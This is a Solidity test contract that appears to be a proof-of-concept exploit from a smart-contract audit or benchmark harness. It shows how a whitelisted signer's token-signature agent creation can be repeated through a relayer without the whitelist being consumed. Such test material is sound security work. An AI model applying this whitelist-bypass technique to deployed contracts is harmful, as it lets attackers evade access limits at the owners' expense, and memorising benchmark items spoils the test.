// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_96_L11_r1 is ExhibitHarness {
    uint256 private constant SIGNER_PK = 0xA11CE;
    address private constant RELAYER = address(0xBEEF);

    function _signDeployment(bytes32 _projectId, string memory _base64Proposal, string memory _serverURL)
        private
        view
        returns (bytes memory sig, address signer)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(_projectId, _base64Proposal, _serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        sig = abi.encodePacked(r, s, v);
        signer = vm.addr(SIGNER_PK);
    }

    function _setupWhitelistedSigner(address signer) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1 ether);
        blueprint.addWhitelistAddress(signer);

        mockToken.mint(signer, 100 ether);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address signer = vm.addr(SIGNER_PK);
        _setupWhitelistedSigner(signer);

        bytes32 project1 = keccak256("project-1");
        bytes32 project2 = keccak256("project-2");
        string memory proposal1 = "proposal-1";
        string memory proposal2 = "proposal-2";
        string memory serverURL = "app.crestal.network";

        (bytes memory sig1,) = _signDeployment(project1, proposal1, serverURL);
        vm.prank(RELAYER);
        blueprint.createAgentWithTokenWithSig(
            project1, proposal1, address(0), serverURL, address(mockToken), sig1
        );

        (,, bytes32[] memory list1) = blueprint.getProjectInfo(project1);
        assertEq(list1.length, 1, "first agent not created");
        assertEq(uint256(blueprint.whitelistUsers(signer)), 1, "whitelist consumed on first call");

        (bytes memory sig2,) = _signDeployment(project2, proposal2, serverURL);
        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            project2,
            proposal2,
            address(0),
            serverURL,
            address(mockToken),
            sig2
        );

        vm.prank(RELAYER);
        bool ok2 = _bypass("whitelistedRepeatedTokenSigCreateAgent", address(blueprint), data2);
        assertTrue(ok2, "bypass failed");

        (,, bytes32[] memory list2) = blueprint.getProjectInfo(project2);
        assertEq(list2.length, 1, "second agent not created");
        assertEq(uint256(blueprint.whitelistUsers(signer)), 1, "whitelist consumed after second call");
    }
}
